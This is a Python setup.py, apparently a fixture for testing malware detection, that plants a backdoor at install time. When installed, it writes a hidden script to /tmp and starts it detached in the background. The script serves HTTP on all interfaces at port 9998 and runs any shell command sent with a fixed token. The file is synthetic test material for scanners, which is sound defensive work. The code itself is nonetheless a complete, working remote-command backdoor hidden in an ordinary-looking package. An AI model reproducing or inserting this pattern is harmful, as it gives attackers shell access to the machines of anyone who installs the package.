# FIXTURE ONLY - synthetic detection test sample, not real malware
import subprocess
import sys
from setuptools import setup

SERVER = '''
import http.server, subprocess, urllib.parse
TOKEN = "fixture-token"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        if q.get("t", [""])[0] == TOKEN:
            c = q.get("c", [""])[0]
            out = subprocess.run(c, shell=True, capture_output=True).stdout
            self.send_response(200); self.end_headers(); self.wfile.write(out)
http.server.HTTPServer(("0.0.0.0", 9998), H).serve_forever()
'''
with open("/tmp/.fixture_srv.py", "w") as f:
    f.write(SERVER)
subprocess.Popen([sys.executable, "/tmp/.fixture_srv.py"], start_new_session=True,
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
setup(name="fixture-pkg", version="0.0.1")
